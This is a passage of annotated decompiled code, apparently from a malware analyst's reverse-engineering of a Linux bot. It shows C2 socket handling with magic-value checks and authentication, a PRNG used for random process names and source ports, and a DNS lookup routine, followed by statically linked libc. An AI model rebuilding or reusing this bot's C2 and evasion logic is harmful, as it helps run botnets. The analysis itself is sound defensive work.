                          (ushort)(relay_magic_1 >> 8 | relay_magic_1 << 8) != 0x22ba) ||
                        ((ushort)(relay_magic_4 >> 8 | relay_magic_4 << 8) != 0x4d4 ||
                         (ushort)(relay_magic_3 >> 8 | relay_magic_3 << 8) != 0x1a6f)) ||
                       ((ushort)(relay_magic_6 >> 8 | relay_magic_6 << 8) != 0xd06 ||
                        (ushort)(relay_magic_5 >> 8 | relay_magic_5 << 8) != 0x1f9c)) goto LAB_0040be70;
                    FUN_0040eb6a(g_c2_socket_fd,incoming_relay_header,0x40d,0x4000);
                    g_c2_last_keepalive_time = FUN_00411720(0);
                  }
                  else {
LAB_0040be70:
                    if (received_relay_header_or_temp[0] < 2) {
                      parse_c2_command(received_command_payload);
                    }
                  }
                }
                goto LAB_0040b61d;
              }
              result_or_socket_fd = *errno_pointer;
              if ((result_or_socket_fd == 4 || result_or_socket_fd == 0xb) || (result_or_socket_fd == 0xb)) goto LAB_0040b61d;
            }
          }
          else {
            socket_option_values_or_loop_state[0] = 0;
            socket_option_values_or_loop_state[3] = 4;
            FUN_00413748(g_c2_socket_fd,1,4,socket_option_values_or_loop_state,socket_option_values_or_loop_state + 3);
            if (socket_option_values_or_loop_state[0] == 0) {
              g_c2_connection_state = 2;
              FUN_00412e50(incoming_relay_header,authentication_relay_frame,0x40d);
              current_time_or_result = FUN_0040eb6a(g_c2_socket_fd,incoming_relay_header,0x40d);
              if (current_time_or_result < 1) {
                disconnect_c2_and_schedule_retry();
              }
              else {
                g_c2_connection_state = 3;
                g_c2_authenticated = 1;
                g_c2_failure_count = 0;
                g_c2_retry_delay_seconds = 1;
              }
              if (g_c2_socket_fd != -1) goto LAB_0040bc6c;
              goto LAB_0040b61d;
            }
          }
LAB_0040bd57:
          disconnect_c2_and_schedule_retry();
        }
      }
      goto LAB_0040b61d;
    }
LAB_0040bb6e:
    FUN_004151e8();
  } while( true );
}






/* =====================================================================
 * 0x0040beac — xorshift128_step
 * Confiança: CONFIRMED
 * PRNG principal do bot.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

void xorshift128_step(void)

{
  undefined4 previous_state_c;
  uint mixed_state_a;
  
  previous_state_c = g_rng_state_c;
  mixed_state_a = g_rng_state_a << 0xf ^ g_rng_state_a;
  g_rng_state_a = g_rng_state_b;
  g_rng_state_c = g_rng_state_d;
  g_rng_state_b = previous_state_c;
  g_rng_state_d = mixed_state_a >> 9 ^ mixed_state_a ^ g_rng_state_d ^ g_rng_state_d >> 0xd;
  return;
}






/* =====================================================================
 * 0x0040bef4 — generate_random_process_name
 * Confiança: CONFIRMED
 * Gera nome pseudoaleatório para o processo.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

void generate_random_process_name(undefined1 *output,int output_length)

{
  byte random_value;
  int index;
  
  for (index = 0; index < output_length; index = index + 1) {
    random_value = xorshift128_step();
    *output = (&DAT_0041dca0)[random_value >> 3];
    output = output + 1;
  }
  return;
}






/* =====================================================================
 * 0x0040bf6e — generate_random_source_port
 * Confiança: CONFIRMED
 * Escolhe porta de origem pseudoaleatória.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

short generate_random_source_port(void)

{
  short source_port;
  uint random_value;
  
  random_value = xorshift128_step();
  if (random_value % 3 == 0) {
    source_port = ((ushort)random_value & 0x3fff) + 0xc000;
  }
  else {
    source_port = (short)((ulong)random_value % 0xfc00) + 0x400;
  }
  return source_port;
}






/* =====================================================================
 * 0x0040bffa — initialize_bot_prng
 * Confiança: CONFIRMED
 * Inicializa estados do PRNG com tempo e PIDs.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

void initialize_bot_prng(void)

{
  uint process_id;
  uint parent_process_id;
  
  g_rng_state_a = FUN_00411720(0);
  process_id = FUN_00411010();
  parent_process_id = FUN_00411038();
  g_rng_state_b = process_id ^ parent_process_id;
  g_rng_state_c = FUN_004119b4();
  g_rng_state_d = g_rng_state_c ^ g_rng_state_b;
  return;
}



/* ========================================================================
 * A PARTIR DESTE PONTO: RUNTIME/LIBC ESTATICAMENTE LIGADOS
 * ========================================================================
 *
 * O código abaixo permanece porque a solicitação é preservar toda a
 * exportação. Em grande parte ele implementa libc, syscalls, stdio, DNS,
 * memória, sinais, threads e inicialização de runtime, e não lógica autoral
 * específica do bot.
 * ======================================================================== */




void FUN_0040c038(char *param_1,char *param_2,int param_3)

{
  char cVar1;
  char *pcVar2;
  char cVar3;
  
  cVar3 = '\0';
  pcVar2 = param_1;
  for (param_3 = param_3 + 1; pcVar2 = pcVar2 + 1, 0 < param_3; param_3 = param_3 + -1) {
    cVar1 = *param_2;
    if (cVar1 == '.' || cVar1 == '\0') {
      *param_1 = cVar3;
      cVar3 = '\0';
      param_1 = pcVar2;
    }
    else {
      cVar3 = cVar3 + '\x01';
      *pcVar2 = cVar1;
    }
    param_2 = param_2 + 1;
  }
  *pcVar2 = '\0';
  return;
}



undefined1  [16] FUN_0040c07e(void)

{
  uint uVar1;
  undefined8 uVar2;
  undefined1 auVar3 [16];
  undefined8 uStack_8;
  
  uVar1 = xorshift128_step();
  uVar1 = uVar1 & 3;
  if ((uVar1 == 0) ||
     (((uVar2 = 0x4040808, uVar1 != 1 && (uVar2 = 0x1010101, uVar1 != 2)) &&
      (uVar2 = 0x1000001, uVar1 != 3)))) {
    uVar2 = 0x8080808;
  }
  auVar3._8_8_ = uStack_8;
  auVar3._0_8_ = uVar2;
  return auVar3;
}



undefined4 FUN_0040c3bf(void)

{
  int iVar1;
  undefined2 local_38;
  undefined2 local_36;
  undefined4 local_34;
  undefined4 local_1c [3];
  
  local_1c[0] = 0x10;
  iVar1 = FUN_0041388c(2,2,0);
  local_34 = 0;
  if (iVar1 != -1) {
    local_38 = 2;
    local_34 = FUN_0040c07e();
    local_36 = 0x3500;
    FUN_0040ecb8(iVar1,&local_38,0x10);
    FUN_0041371c(iVar1,&local_38,local_1c);
    FUN_0040f266(iVar1);
  }
  return local_34;
}



undefined4 FUN_0040c42d(undefined8 param_1,undefined1 param_2,short param_3)

{
  char cVar1;
  undefined4 uVar2;
  short sVar3;
  ushort uVar4;
  int iVar5;
  int iVar6;
  uint uVar7;
  long lVar8;
  undefined4 *puVar9;
  byte bVar10;
  ulong uVar11;
  ulong uVar12;
  ushort *puVar13;
  long lVar14;
  char *pcVar15;
  short *psVar16;
  char *pcVar17;
  undefined4 *puVar18;
  ushort uVar19;
  int local_10e0;
  undefined1 local_10d8 [6];
  ushort local_10d2;
  char local_10cc [4];
  char acStack_10c8 [2032];
  ushort local_8d8;
  undefined1 local_8d6;
  undefined1 local_8d5;
  undefined2 local_8d4;
  undefined2 local_8d2;
  undefined2 local_8d0;
  undefined2 local_8ce;
  short local_8cc [1018];
  ulong local_d8 [16];
  undefined2 local_58;
  undefined2 local_56;
  undefined4 local_54;
  undefined8 local_48;
  undefined8 local_40;
  
  FUN_00412ec0(&local_8d8,0,0x800);
  FUN_00412ec0(&local_8d8,0,0x800);
  FUN_0040c038(local_8cc,param_1,param_2);
  uVar11 = 0xffffffffffffffff;
  psVar16 = local_8cc;
  do {
    if (uVar11 == 0) break;
    uVar11 = uVar11 - 1;
    sVar3 = *psVar16;
    psVar16 = (short *)((long)psVar16 + 1);
  } while ((char)sVar3 != '\0');
  uVar11 = ~uVar11;
  uVar4 = xorshift128_step();
  local_8d6 = 1;
  local_8d5 = 0;
  local_8d4 = 0x100;
  local_8d2 = 0;
  local_8d8 = uVar4 >> 8 | uVar4 << 8;
  local_8d0 = 0;
  local_8ce = 0;
  *(undefined2 *)((long)local_8cc + uVar11 + 2) = 0x100;
  *(short *)((long)local_8cc + uVar11) = param_3 << 8;
  local_10e0 = 1;
  do {
    iVar5 = FUN_0041388c(2,2,0);
    if (iVar5 == -1) {
LAB_0040c6cd:
      FUN_0040f266(iVar5);
      FUN_004151e8(1);
    }
    else {
      local_58 = 2;
      local_54 = FUN_0040c07e();
      local_56 = 0x3500;
      iVar6 = FUN_0040ecb8(iVar5,&local_58,0x10);
      if ((iVar6 == -1) ||
         (lVar14 = (long)((int)uVar11 + 0x10), lVar8 = FUN_0040eb6a(iVar5,&local_8d8,lVar14,0x4000),
         lVar8 != lVar14)) goto LAB_0040c6cd;
      uVar7 = FUN_0040f1f8(iVar5,3,0);
      FUN_0040f1f8(iVar5,4,uVar7 | 0x800);
      lVar8 = 0;
      do {
        local_d8[lVar8] = 0;
        lVar8 = lVar8 + 1;
      } while (lVar8 != 0x10);
      bVar10 = (byte)iVar5 & 0x3f;
      local_d8[(ulong)(long)iVar5 >> 6] = local_d8[(ulong)(long)iVar5 >> 6] | 1L << bVar10;
      local_48 = 10;
      local_40 = 0;
      iVar6 = FUN_004115f4(iVar5 + 1,local_d8,0,0,&local_48);
      if ((iVar6 == -1) || (iVar6 == 0)) goto LAB_0040c6cd;
      if (((long)local_d8[(ulong)(long)iVar5 >> 6] >> bVar10 & 1U) != 0) {
        FUN_00412ec0(local_10d8,0,0x800);
        FUN_00412ec0(local_10d8,0,0x800);
        iVar6 = FUN_0040ec02(iVar5,local_10d8,0x800,0x4000,0);
        uVar12 = 0xffffffffffffffff;
        psVar16 = local_8cc;
        do {
          if (uVar12 == 0) break;
          uVar12 = uVar12 - 1;
          sVar3 = *psVar16;
          psVar16 = (short *)((long)psVar16 + 1);
        } while ((char)sVar3 != '\0');
        if (~uVar12 + 0x10 <= (ulong)(long)iVar6) {
          uVar12 = 0xffffffffffffffff;
          pcVar15 = local_10cc;
          do {
            if (uVar12 == 0) break;
            uVar12 = uVar12 - 1;
            cVar1 = *pcVar15;
            pcVar15 = pcVar15 + 1;
          } while (cVar1 != '\0');
          pcVar15 = local_10cc + ~uVar12 + 4;
          if (((ushort)((ushort)local_10d8._0_4_ >> 8 | (ushort)local_10d8._0_4_ << 8) == uVar4) &&
             (uVar19 = local_10d2 >> 8 | local_10d2 << 8, uVar19 != 0)) {
            puVar9 = (undefined4 *)FUN_00414368(uVar19,4);
            iVar6 = 0;
            puVar18 = puVar9;
            if (puVar9 == (undefined4 *)0x0) {
              FUN_0040f266(iVar5);
              return 0;
            }
            do {
              if ((int)(uint)uVar19 <= iVar6) {
                uVar11 = xorshift128_step();
                uVar2 = puVar9[(uVar11 & 0xffffffff) % (ulong)uVar19];
                FUN_00414693(puVar9);
                FUN_0040f266(iVar5);
                return uVar2;
              }
              puVar13 = (ushort *)(pcVar15 + 2);
              if (*pcVar15 != -0x40) {
                uVar11 = 0xffffffffffffffff;
                pcVar17 = pcVar15;
                do {
                  if (uVar11 == 0) break;
                  uVar11 = uVar11 - 1;
                  cVar1 = *pcVar17;
                  pcVar17 = pcVar17 + 1;
                } while (cVar1 != '\0');
                puVar13 = (ushort *)(pcVar15 + ~uVar11);
              }
              uVar4 = puVar13[4] >> 8 | puVar13[4] << 8;
              if (((ushort)(*puVar13 >> 8 | *puVar13 << 8) == 1) && (uVar4 == 4)) {
                *puVar18 = *(undefined4 *)(puVar13 + 5);
              }
              iVar6 = iVar6 + 1;
              puVar18 = puVar18 + 1;
              pcVar15 = (char *)((long)puVar13 + (ulong)uVar4 + 10);
            } while( true );
          }
        }
        goto LAB_0040c6cd;
      }
    }
    local_10e0 = local_10e0 + 1;
    if (local_10e0 == 0x10) {
      return 0;
    }
  } while( true );
}



undefined ** FUN_0040c7ac(void)

{
  undefined **ppuVar1;
  
  ppuVar1 = &PTR_LOOP_00528160;
  if ((&stack0x00000000 < DAT_0052d2d8) &&
     ((&stack0x00000000 < DAT_0052d2e0 ||
      (ppuVar1 = (undefined **)&DAT_00528460, DAT_0052d2e8 <= &stack0x00000000)))) {
    if (DAT_0053b9d8 != 0) {
      ppuVar1 = (undefined **)FUN_0040f2e6();
      return ppuVar1;
    }
    ppuVar1 = (undefined **)(((ulong)&stack0x00000000 | 0x1fffff) - 0x2ff);
  }
  return ppuVar1;
}



undefined1  [16] FUN_0040c7f1(void)

{
  long lVar1;
  undefined1 auVar2 [16];
  undefined8 uStack_8;
  
  lVar1 = FUN_0040c7ac();
  auVar2._8_8_ = uStack_8;
  auVar2._0_8_ = *(undefined8 *)(lVar1 + 0x90);
  return auVar2;
}



undefined8 FUN_0040c803(void)

{
  long lVar1;
  
  lVar1 = FUN_0040c7ac();
  return *(undefined8 *)(lVar1 + 0x80);
}



undefined8 FUN_0040c818(long param_1,long param_2)

{
  undefined8 uVar1;
  undefined8 uStack_18;
  
  if (param_2 == 0) {
    FUN_0040e875(*(undefined8 *)(param_1 + 0x30),param_1);
  }
  else if (*(char *)(param_1 + 0x78) != '\0') {
    return uStack_18;
  }
  *(long *)(param_1 + 0x2d8) = param_2;
  if (param_2 != 0) {
    return uStack_18;
  }
  uVar1 = FUN_0040e91f(*(undefined8 *)(param_1 + 0x30));
  return uVar1;
}



undefined ** FUN_0040c859(void)

{
  undefined **ppuVar1;
  
  ppuVar1 = &PTR_LOOP_00528160;
  if ((&stack0x00000000 < DAT_0052d2d8) &&
     ((&stack0x00000000 < DAT_0052d2e0 ||
      (ppuVar1 = (undefined **)&DAT_00528460, DAT_0052d2e8 <= &stack0x00000000)))) {
    if (DAT_0053b9d8 != 0) {
      ppuVar1 = (undefined **)FUN_0040f2e6();
      return ppuVar1;
    }
    ppuVar1 = (undefined **)(((ulong)&stack0x00000000 | 0x1fffff) - 0x2ff);
  }
  return ppuVar1;
}



void thunk_FUN_0040f494(long param_1)

{
  undefined1 auStack_98 [136];
  
  FUN_0041169c(2,0,auStack_98);
  FUN_00413900(auStack_98,DAT_0052876c);
  *(undefined4 *)(param_1 + 0x38) = 0;
  do {
    FUN_004116f4(auStack_98);
  } while (*(int *)(param_1 + 0x38) != DAT_0052876c);
  return;
}



// WARNING: Globals starting with '_' overlap smaller symbols at the same address

undefined8 FUN_0040c8eb(undefined8 param_1,undefined8 param_2)

{
  undefined *puVar1;
  bool bVar2;
  undefined *puVar3;
  long lVar4;
  int *piVar5;
  ulong uVar6;
  undefined8 *puVar7;
  undefined *puStack_1c8;
  undefined4 uStack_1c0;
  long lStack_1b8;
  undefined *puStack_118;
  undefined1 *puStack_110;
  undefined *puStack_100;
  undefined *puStack_f8;
  undefined *puStack_f0;
  undefined8 uStack_e8;
  undefined8 uStack_d0;
  undefined *local_c8;
  undefined4 local_c0;
  
  uStack_d0 = 0x40c901;
  puVar3 = (undefined *)FUN_0040c859();
  puVar3[0x78] = 1;
  puVar3[0x79] = 0;
  uStack_d0 = 0x40c914;
  FUN_0040fe9d(param_2);
  uStack_d0 = 0x40c919;
  FUN_0040e3c9();
  uStack_d0 = 0x40c925;
  FUN_0040e875(*(undefined8 *)(puVar3 + 0x30),puVar3);
  *(undefined8 *)(puVar3 + 0x58) = param_1;
  if ((*(int *)(puVar3 + 0x2a4) != 0) && (((DAT_0053b9dc | *(uint *)(puVar3 + 0x2a8)) & 0x100) != 0)
     ) {
    *(undefined4 *)(puVar3 + 0x2b0) = 9;
    *(undefined **)(puVar3 + 0x2b8) = puVar3;
    uStack_d0 = 0x40c960;
    _DAT_0053b9e8 = puVar3;
    FUN_0041067d();
  }
  lVar4 = *(long *)(puVar3 + 0x68);
  puVar3[0x50] = 1;
  uStack_d0 = 0x40c971;
  FUN_0040e91f();
  if (lVar4 != 0) {
    uStack_d0 = 0x40c97e;
    FUN_0040f486();
  }
  puVar1 = PTR_LOOP_00528760;
  if ((puVar3 == PTR_LOOP_00528760) && (-1 < DAT_00528768)) {
    local_c8 = PTR_LOOP_00528760;
    local_c0 = 3;
    do {
      uStack_d0 = 0x40c9b2;
      lVar4 = FUN_00411790(DAT_00528768,&local_c8,0xa8);
      if (lVar4 != -1) break;
      uStack_d0 = 0x40c9bc;
      piVar5 = (int *)FUN_0040c803();
    } while (*piVar5 == 4);
    uStack_d0 = 0x40c9c9;
    thunk_FUN_0040f494();
    uStack_d0 = 0x40c9d0;
    FUN_0041503c();
  }
  lVar4 = 0;
  uStack_d0 = 0x40c9d7;
  FUN_00410ea8();
  puVar7 = &uStack_d0;
  FUN_0040c8eb();
  puStack_f8 = puVar1;
  puStack_f0 = puVar3;
  uStack_e8 = param_1;
  puStack_100 = (undefined *)FUN_0040c859();
  uVar6 = (ulong)((uint)lVar4 & 0x3ff);
  puStack_110 = &LAB_0040c89e;
  puVar3 = &DAT_00520140 + uVar6 * 0x20;
  puStack_118 = puVar3;
  FUN_0040e875(puVar3,puStack_100);
  puVar1 = (&PTR_LOOP_00520150)[uVar6 * 4];
  if ((puVar1 == (undefined *)0x0) || (*(long *)(puVar1 + 0x20) != lVar4)) {
    FUN_0040e91f(puVar3);
    return 3;
  }
  if (puVar1 == puStack_100) {
    FUN_0040e91f(puVar3);
    return 0x23;
  }
  if ((puVar1[0x51] != '\0') || (*(long *)(puVar1 + 0x68) != 0)) {
    FUN_0040e91f(puVar3);
    return 0x16;
  }
  if (puVar1[0x50] != '\0') goto LAB_0040cb6f;
  FUN_0040c818(puStack_100,&puStack_118);
  if ((puStack_100[0x7a] == '\0') || (bVar2 = true, puStack_100[0x78] != '\0')) {
    bVar2 = false;
    *(undefined **)(puVar1 + 0x68) = puStack_100;
  }
  FUN_0040e91f(puVar3);
  if (bVar2) {
    FUN_0040c818(puStack_100,0);
LAB_0040cb53:
    FUN_0040c8eb(0xffffffffffffffff,&puStack_1c8);
  }
  else {
    thunk_FUN_0040f494(puStack_100);
    FUN_0040c818(puStack_100,0);
    if ((puStack_100[0x2d0] != '\0') && (puStack_100[0x78] == '\0')) {
      puStack_100[0x2d0] = 0;
      goto LAB_0040cb53;
    }
  }
  FUN_0040e875(puVar3,puStack_100);
LAB_0040cb6f:
  if (puVar7 != (undefined8 *)0x0) {
    *puVar7 = *(undefined8 *)(puVar1 + 0x58);
  }
  FUN_0040e91f(puVar3);
  if (-1 < DAT_00528768) {
    uStack_1c0 = 1;
    puStack_1c8 = puStack_100;
    lStack_1b8 = lVar4;
    do {
      lVar4 = FUN_00411790(DAT_00528768,&puStack_1c8,0xa8);
      if (lVar4 != -1) {
        return 0;
      }
      piVar5 = (int *)FUN_0040c803();
    } while (*piVar5 == 4);
  }
  return 0;
}



undefined8 FUN_0040c9e3(long param_1,undefined8 *param_2)

{
  undefined *puVar1;
  undefined *puVar2;
  bool bVar3;
  ulong uVar4;
  long lVar5;
  int *piVar6;
  undefined *local_f8;
  undefined4 local_f0;
  long local_e8;
  undefined *local_48;
  undefined1 *local_40;
  undefined *local_30;
  
  local_30 = (undefined *)FUN_0040c859();
  uVar4 = (ulong)((uint)param_1 & 0x3ff);
  local_40 = &LAB_0040c89e;
  puVar1 = &DAT_00520140 + uVar4 * 0x20;
  local_48 = puVar1;
  FUN_0040e875(puVar1,local_30);
  puVar2 = (&PTR_LOOP_00520150)[uVar4 * 4];
  if ((puVar2 == (undefined *)0x0) || (*(long *)(puVar2 + 0x20) != param_1)) {
    FUN_0040e91f(puVar1);
    return 3;
  }
  if (puVar2 == local_30) {
    FUN_0040e91f(puVar1);
    return 0x23;
  }
  if ((puVar2[0x51] != '\0') || (*(long *)(puVar2 + 0x68) != 0)) {
    FUN_0040e91f(puVar1);
    return 0x16;
  }
  if (puVar2[0x50] != '\0') goto LAB_0040cb6f;
  FUN_0040c818(local_30,&local_48);
  if ((local_30[0x7a] == '\0') || (bVar3 = true, local_30[0x78] != '\0')) {
    bVar3 = false;
    *(undefined **)(puVar2 + 0x68) = local_30;
  }
  FUN_0040e91f(puVar1);
  if (bVar3) {
    FUN_0040c818(local_30,0);
LAB_0040cb53:
    FUN_0040c8eb(0xffffffffffffffff,&local_f8);
  }
  else {
    thunk_FUN_0040f494(local_30);
    FUN_0040c818(local_30,0);
    if ((local_30[0x2d0] != '\0') && (local_30[0x78] == '\0')) {
      local_30[0x2d0] = 0;
      goto LAB_0040cb53;
    }
  }
  FUN_0040e875(puVar1,local_30);
LAB_0040cb6f:
  if (param_2 != (undefined8 *)0x0) {
    *param_2 = *(undefined8 *)(puVar2 + 0x58);
  }
  FUN_0040e91f(puVar1);
  if (-1 < DAT_00528768) {
    local_f0 = 1;
    local_f8 = local_30;
    local_e8 = param_1;
    do {
      lVar5 = FUN_00411790(DAT_00528768,&local_f8,0xa8);
      if (lVar5 != -1) {
        return 0;
      }
      piVar6 = (int *)FUN_0040c803();
    } while (*piVar6 == 4);
  }
  return 0;
}



undefined1  [16] FUN_0040ccac(int param_1)

{
  undefined1 auVar1 [16];
  int iVar2;
  int local_18;
  undefined1 auStack_14 [12];
  
  if (DAT_0052848c < param_1) {
    iVar2 = FUN_004114f0(1);
    local_18 = param_1 + 1;
    if (iVar2 <= param_1) {
      local_18 = param_1;
    }
    FUN_004115a0(DAT_00528488,1,&local_18);
    DAT_0052848c = param_1;
  }
  auVar1._4_12_ = auStack_14;
  auVar1._0_4_ = local_18;
  return auVar1;
}



void FUN_0040cced(void)

{
  long lVar1;
  int *piVar2;
  bool bVar3;
  undefined8 local_b8;
  undefined4 local_b0;
  
  bVar3 = DAT_00529030 == 0;
  DAT_00529030 = 1;
  if (bVar3 && DAT_00529034 != 0) {
    local_b8 = 0;
    local_b0 = 6;
    do {
      lVar1 = FUN_00411790(DAT_00528768,&local_b8,0xa8);
      if (lVar1 != -1) {
        return;
      }
      piVar2 = (int *)FUN_0040c803();
    } while (*piVar2 == 4);
  }
  return;
}



void FUN_0040cd54(undefined4 param_1,int param_2)

{
  undefined8 *puVar1;
  
  for (puVar1 = *(undefined8 **)PTR_LOOP_00528760; puVar1 != (undefined8 *)PTR_LOOP_00528760;
      puVar1 = (undefined8 *)*puVar1) {
    FUN_004110b0(*(undefined4 *)(puVar1 + 5),param_1);
  }
  if (param_2 != 0) {
    FUN_004110b0(*(undefined4 *)(puVar1 + 5),param_1);
    return;
  }
  return;
}



void FUN_0040cd97(long param_1)

{
  undefined4 uVar1;
  long lVar2;
  int *piVar3;
  undefined **ppuVar4;
  ulong uVar5;
  undefined4 *puVar6;
  int iVar7;
  undefined8 *puVar8;
  long local_c8;
  undefined4 local_c0;
  undefined4 local_18 [4];
  
  uVar1 = FUN_00411010();
  *(undefined4 *)(param_1 + 0x28) = uVar1;
  FUN_0041169c(2,param_1 + 0xc0,0);
  iVar7 = *(int *)(param_1 + 0x140);
  if (iVar7 < 0) {
    if (DAT_0052848c < 1) goto LAB_0040cdf9;
    uVar1 = *(undefined4 *)(param_1 + 0x28);
    puVar6 = local_18;
    local_18[0] = 0;
    iVar7 = 0;
  }
  else {
    uVar1 = *(undefined4 *)(param_1 + 0x28);
    puVar6 = (undefined4 *)(param_1 + 0x144);
  }
  FUN_004115a0(uVar1,iVar7,puVar6);
LAB_0040cdf9:
  if ((DAT_0053b9f0 != 0) && (0 < DAT_00528774)) {
    local_c0 = 5;
    local_c8 = param_1;
    do {
      lVar2 = FUN_00411790(DAT_00528768,&local_c8,0xa8);
      if (lVar2 != -1) break;
      piVar3 = (int *)FUN_0040c803();
    } while (*piVar3 == 4);
    FUN_0040f494(param_1);
  }
  ppuVar4 = (undefined **)(**(code **)(param_1 + 0xb0))(*(undefined8 *)(param_1 + 0xb8));
  FUN_0040c8eb(ppuVar4,&local_c8);
  uVar1 = FUN_00411010();
  *(undefined4 *)(ppuVar4 + 5) = uVar1;
  FUN_0040e875(ppuVar4[6],0);
  FUN_0040e91f(ppuVar4[6]);
  FUN_0040cd97();
  uVar5 = (ulong)((uint)ppuVar4[4] & 0x3ff);
  lVar2 = uVar5 * 0x20;
  FUN_0040e875(&DAT_00520140 + lVar2,0);
  (&PTR_LOOP_00520150)[uVar5 * 4] = (undefined *)0x0;
  *(undefined8 *)(&DAT_00520158 + lVar2) = 0xffffffffffffffff;
  FUN_0040e91f(&DAT_00520140 + lVar2);
  DAT_00528140 = DAT_00528140 + -1;
  puVar8 = (undefined8 *)ppuVar4[0x5c];
  while (puVar8 != (undefined8 *)0x0) {
    puVar8 = (undefined8 *)*puVar8;
    FUN_00414693();
  }
  puVar8 = (undefined8 *)ppuVar4[0x5d];
  while (puVar8 != (undefined8 *)0x0) {
    puVar8 = (undefined8 *)*puVar8;
    FUN_00414693();
  }
  if ((ppuVar4 != &PTR_LOOP_00528160) && (*(int *)(ppuVar4 + 0x50) == 0)) {
    if (ppuVar4[0x52] != (undefined *)0x0) {
      FUN_00411178(ppuVar4[0x51]);
    }
    FUN_00411178(ppuVar4 + -0x3ffa0,0x200000);
    return;
  }
  return;
}



void FUN_0040ce82(undefined **param_1)

{
  ulong uVar1;
  long lVar2;
  undefined8 *puVar3;
  
  uVar1 = (ulong)((uint)param_1[4] & 0x3ff);
  lVar2 = uVar1 * 0x20;
  FUN_0040e875(&DAT_00520140 + lVar2,0);
  (&PTR_LOOP_00520150)[uVar1 * 4] = (undefined *)0x0;
  *(undefined8 *)(&DAT_00520158 + lVar2) = 0xffffffffffffffff;
  FUN_0040e91f(&DAT_00520140 + lVar2);
  DAT_00528140 = DAT_00528140 + -1;
  puVar3 = (undefined8 *)param_1[0x5c];
  while (puVar3 != (undefined8 *)0x0) {
    puVar3 = (undefined8 *)*puVar3;
    FUN_00414693();
  }
  puVar3 = (undefined8 *)param_1[0x5d];
  while (puVar3 != (undefined8 *)0x0) {
    puVar3 = (undefined8 *)*puVar3;
    FUN_00414693();
  }
  if ((param_1 != &PTR_LOOP_00528160) && (*(int *)(param_1 + 0x50) == 0)) {
    if (param_1[0x52] != (undefined *)0x0) {
      FUN_00411178(param_1[0x51]);
    }
    FUN_00411178(param_1 + -0x3ffa0,0x200000);
    return;
  }
  return;
}



void thunk_FUN_0040f486(long param_1)

{
  FUN_004110b0(*(undefined4 *)(param_1 + 0x28),DAT_0052876c);
  return;
}



// WARNING: Globals starting with '_' overlap smaller symbols at the same address

void FUN_0040cf49(void)

{
  char cVar1;
  long *plVar2;
  int iVar3;
  long *plVar4;
  uint local_14;
  
  do {
    iVar3 = FUN_00411788(0xffffffff,&local_14,0x80000001);
    if (iVar3 < 1) {
      return;
    }
    plVar2 = *(long **)PTR_LOOP_00528760;
    do {
      plVar4 = plVar2;
      if (plVar4 == (long *)PTR_LOOP_00528760) goto LAB_0040cfe5;
      plVar2 = (long *)*plVar4;
    } while ((int)plVar4[5] != iVar3);
    plVar2[1] = plVar4[1];
    *(long **)plVar4[1] = plVar2;
    FUN_0040e875(plVar4[6],0);
    *(undefined1 *)((long)plVar4 + 0x52) = 1;
    if ((*(int *)((long)plVar4 + 0x2a4) != 0) &&
       (((DAT_0053b9dc | *(uint *)(plVar4 + 0x55)) & 0x800) != 0)) {
      *(undefined4 *)(plVar4 + 0x56) = 0xc;
      plVar4[0x57] = (long)plVar4;
      _DAT_0053b9e8 = plVar4;
      FUN_0041067e();
    }
    cVar1 = *(char *)((long)plVar4 + 0x51);
    FUN_0040e91f(plVar4[6]);
    if (cVar1 != '\0') {
      FUN_0040ce82(plVar4);
    }
LAB_0040cfe5:
    if ((DAT_00529034 != 0) && (*(undefined **)PTR_LOOP_00528760 == PTR_LOOP_00528760)) {
      thunk_FUN_0040f486();
    }
    if ('\0' < (char)(((byte)local_14 & 0x7f) + 1) >> 1) {
      FUN_0040cd54(local_14 & 0x7f,1);
      FUN_00410ea8();
    }
  } while( true );
}



// WARNING: Globals starting with '_' overlap smaller symbols at the same address

void FUN_0040d048(undefined4 param_1)

{
  undefined *puVar1;
  undefined4 uVar2;
  undefined *puVar3;
  long lVar4;
  int iVar5;
  int iVar6;
  int iVar7;
  undefined4 uVar8;
  uint uVar9;
  long lVar10;
  int *piVar11;
  long lVar12;
  undefined4 *puVar13;
  ulong uVar14;
  long lVar15;
  undefined8 *puVar16;
  long *plVar17;
  undefined8 *puVar18;
  ulong uVar19;
  long lVar20;
  long lVar21;
  ulong local_198;
  undefined8 *local_178;
  undefined4 local_170;
  uint local_168;
  undefined4 uStack_164;
  long local_160;
  long local_158;
  undefined1 local_150 [136];
  undefined1 local_c8 [128];
  undefined4 local_48;
  undefined2 local_44;
  byte local_42;
  
  PTR_DAT_005284e0 = &DAT_005284e8;
  _DAT_005284f0 = &DAT_005284f8;
  FUN_00413938(local_c8);
  FUN_00413900(local_c8,DAT_00528770);
  FUN_00413900(local_c8,5);
  if ((DAT_0053b9f0 != 0) && (0 < DAT_00528774)) {
    FUN_00413900(local_c8);
  }
  FUN_0041169c(2,local_c8,0);
  FUN_0040ccac(*(undefined4 *)(PTR_LOOP_00528760 + 0x2c));
  do {
    lVar10 = FUN_004114a0(param_1,&local_178,0xa8);
    if (lVar10 != -1) break;
    piVar11 = (int *)FUN_0040c803();
  } while (*piVar11 == 4);
  local_44 = 1;
  local_48 = param_1;
switchD_0040d18c_default:
  iVar5 = FUN_004112d8(&local_48,1,2000);
  iVar6 = FUN_00411038();
  if (iVar6 != 1) goto LAB_0040d147;
  FUN_0040cd54(9,0);
  goto LAB_0040d6ca;
LAB_0040d147:
  if (DAT_00529030 != 0) {
    DAT_00529030 = 0;
    FUN_0040cf49();
  }
  if ((iVar5 != 1) || ((local_42 & 1) == 0)) goto switchD_0040d18c_default;
  FUN_004114a0(param_1,&local_178,0xa8);
  lVar4 = local_158;
  lVar10 = local_160;
  puVar16 = local_178;
  switch(local_170) {
  case 0:
    break;
  case 1:
    lVar10 = CONCAT44(uStack_164,local_168);
    uVar9 = local_168 & 0x3ff;
    puVar1 = &DAT_00520140 + (ulong)uVar9 * 0x20;
    FUN_0040e875(puVar1,0);
    puVar3 = (&PTR_LOOP_00520150)[(ulong)uVar9 * 4];
    if ((puVar3 != (undefined *)0x0) && (*(long *)(puVar3 + 0x20) == lVar10)) {
      if (puVar3[0x52] != '\0') {
        FUN_0040e91f(puVar1);
        FUN_0040ce82(puVar3);
        goto switchD_0040d18c_default;
      }
